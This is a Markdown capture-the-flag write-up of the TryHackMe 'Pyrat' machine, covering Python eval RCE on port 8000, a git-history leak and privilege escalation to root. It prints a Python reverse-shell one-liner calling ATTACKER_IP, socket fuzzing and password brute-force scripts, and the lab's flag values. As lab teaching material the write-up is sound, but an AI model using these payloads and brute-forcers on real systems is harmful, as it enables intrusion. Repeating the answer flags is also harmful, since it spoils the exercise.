---
tags:
  - CTF
  - TryHackMe
  - writeup
  - python
  - RCE
  - git
  - fuzzing
  - boot-to-root
difficulty: Easy/Medium
platform: TryHackMe
date: 2026-03-21
status: Pwned ✅
flags:
  user: 996bdb1f619a68361417cabca5454705
  root: ba5ed03e9e74bb98054438480165e221
---

# Pyrat — TryHackMe

> *Test your enumeration skills on this boot-to-root machine.*

## Summary

Pyrat exposes a raw Python `eval()` socket on port 8000 masquerading as an HTTP server. Nmap's service fingerprinting reveals the behavior immediately — HTTP verbs like `GET` and `OPTIONS` return Python `NameError` exceptions. This leads to unauthenticated RCE, a git history leak revealing a hidden admin endpoint, and a socket-level password brute-force to gain a root shell.

**Key techniques:** Raw socket RCE → git history enumeration → custom endpoint fuzzer → password brute-force → root PTY shell

---

## Recon

### Nmap

```bash
nmap -sV -p- --min-rate 5000 10.65.175.58
```

```
PORT     STATE SERVICE  VERSION
22/tcp   open  ssh      OpenSSH 8.2p1 Ubuntu 4ubuntu0.13
8000/tcp open  http-alt SimpleHTTP/0.6 Python/3.11.2
```

### Key Observation

Nmap's fingerprint strings on port 8000 immediately reveal the vulnerability:

```
GetRequest:    name 'GET' is not defined
HTTPOptions:   name 'OPTIONS' is not defined
Help:          name 'HELP' is not defined
FourOhFourRequest: invalid syntax (<string>, line 1)
```

Python is `eval()`-ing raw socket input. HTTP verbs are being treated as Python expressions — `GET` fails as an undefined variable name. **This is not an HTTP server — it's a Python REPL exposed on a socket.**

Curl confirms:
```bash
curl http://10.65.175.58:8000
# Try a more basic connection
```

---

## Exploitation — Initial Shell (www-data)

### Confirm RCE

```bash
nc 10.65.175.58 8000
print("hello")
# hello
```

RCE confirmed. The server executes arbitrary Python.

### Reverse Shell

Start listener on attack box:
```bash
nc -lvnp 4444
```

Send reverse shell payload via netcat (single line, no line breaks):
```python
import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("ATTACKER_IP",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])
```

**Shell obtained as `www-data`.**

> [!tip] Common pitfalls
> - Don't forget the closing `)` on `subprocess.call()`
> - Replace `ATTACKER_IP` with your actual `tun0` address (`ip a show tun0`)

---

## Enumeration — Git History

### Locating the Repo

```bash
find / -name ".git" -type d 2>/dev/null
# /opt/dev/.git
```

### Git Ownership Bypass

Git blocks access because www-data doesn't own the repo:

```bash
export HOME=/tmp
git config --global --add safe.directory /opt/dev
cd /opt/dev
```

### Reading the History

```bash
git log --oneline
# 0a3c36d (HEAD -> master) Added shell endpoint

git log -p
```

The single commit adds `pyrat.py.old`, which leaks the server's routing logic:

```python
def switch_case(client_socket, data):
    if data == 'some_endpoint':       # <-- hidden admin endpoint
        get_this_enpoint(client_socket)
    else:
        uid = os.getuid()
        if (uid == 0):
            change_uid()
        if data == 'shell':           # <-- root shell trigger
            shell(client_socket)
        else:
            exec_python(client_socket, data)   # <-- what we hit initially

def shell(client_socket):
    import pty
    os.dup2(client_socket.fileno(), 0)
    os.dup2(client_socket.fileno(), 1)
    os.dup2(client_socket.fileno(), 2)
    pty.spawn("/bin/sh")
```

**Key findings:**
- There is a **special named endpoint** (not literally `some_endpoint`) that triggers an admin function
- `shell` only spawns a shell when running as **uid 0 (root)**
- The endpoint name must be fuzzed

---

## Endpoint Fuzzing

### Fuzzer Script

```python
import socket

TARGET = "10.65.175.58"
PORT = 8000
WORDLIST = "/usr/share/wordlists/dirb/common.txt"

with open(WORDLIST, "r", errors="ignore") as f:
    for word in f:
        word = word.strip()
        if not word or word.startswith("#"):
            continue
        try:
            s = socket.socket()
            s.settimeout(3)
            s.connect((TARGET, PORT))
            s.send((word + "\n").encode())
            resp = s.recv(1024).decode(errors="ignore").strip()
            s.close()
            if resp and "not defined" not in resp and "invalid syntax" not in resp and "cannot contain" not in resp:
                print(f"[+] HIT: '{word}' → '{resp}'")
        except:
            pass
```

### Result

```
[+] HIT: 'admin' → 'Password:'
```

The endpoint is **`admin`**.

> [!note] Wordlist choice
> `dirb/common.txt` (~4600 words) is ideal here — it's full of short web-style keywords, runs in under 5 minutes, and is much more targeted than rockyou for endpoint discovery.

---

## Password Brute-Force

### Password Fuzzer

```python
import socket

TARGET = "10.65.175.58"
PORT = 8000
WORDLIST = "/usr/share/wordlists/rockyou.txt"

with open(WORDLIST, "r", errors="ignore") as f:
    for i, password in enumerate(f):
        password = password.strip()
        if not password:
            continue
        try:
            s = socket.socket()
            s.settimeout(3)
            s.connect((TARGET, PORT))
            s.send(b"admin\n")
            s.recv(1024)                          # consume "Password:"
            s.send((password + "\n").encode())
            resp = s.recv(1024).decode(errors="ignore").strip()
            s.close()
            if i % 1000 == 0:
                print(f"[*] Trying #{i}: {password}")
            if resp and "Password" not in resp and "incorrect" not in resp.lower():
                print(f"[+] FOUND: '{password}' → '{resp}'")
                break
        except:
            pass
```

### Result

```
[*] Trying #0: 123456
[+] FOUND: 'abc123' → 'Welcome Admin!!! Type "shell" to begin'
```

**Password: `abc123`** (hit within the first 1000 rockyou entries)

---

## Privilege Escalation — Root Shell

The admin session runs as root (uid 0), so the `shell` command spawns a root PTY:

```bash
nc 10.65.175.58 8000
```
```
admin
Password:
abc123
Welcome Admin!!! Type "shell" to begin
shell
#
```

**Root shell obtained.**

---

## Flags

```bash
cat /root/root.txt
# ba5ed03e9e74bb98054438480165e221

cat /home/*/user.txt
# 996bdb1f619a68361417cabca5454705
```

---

## Attack Chain

```
Nmap fingerprint reveals Python eval on port 8000
        ↓
Netcat → Python reverse shell → www-data
        ↓
find / → /opt/dev/.git
        ↓
HOME=/tmp → git safe.directory → git log -p
        ↓
pyrat.py.old leaks routing logic + hidden endpoint
        ↓
Socket fuzzer (dirb/common.txt) → "admin" endpoint found
        ↓
Socket password fuzzer (rockyou.txt) → "abc123"
        ↓
admin → abc123 → shell → root PTY
        ↓
root.txt + user.txt ✅
```

---

## Lessons Learned

- **Nmap service fingerprinting is underrated.** The Python eval behavior was completely visible in the `fingerprint-strings` output before any manual interaction.
- **Git history is a goldmine.** Even a single commit with deleted files can leak application logic, credentials, and hidden endpoints.
- **Custom socket fuzzers beat HTTP tools here.** Standard web fuzzers (ffuf, gobuster) would have missed this entirely — the server isn't HTTP, it's a raw Python socket.
- **Wordlist selection matters.** Using `dirb/common.txt` for endpoint discovery and `rockyou.txt` for passwords is the right split — each list is optimized for its use case.
- **`HOME=/tmp` bypass for git ownership.** Useful pattern when running as a low-priv user blocked from writing to `/root/.gitconfig`.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap -sV` | Service fingerprinting — revealed Python eval |
| `nc` | Raw socket interaction + reverse shell listener |
| `git log -p` | Full diff history revealing source code |
| Custom Python fuzzer | Endpoint discovery via `dirb/common.txt` |
| Custom Python fuzzer | Password brute-force via `rockyou.txt` |

---

*TryHackMe — Pyrat | Pwned 2026-03-21*
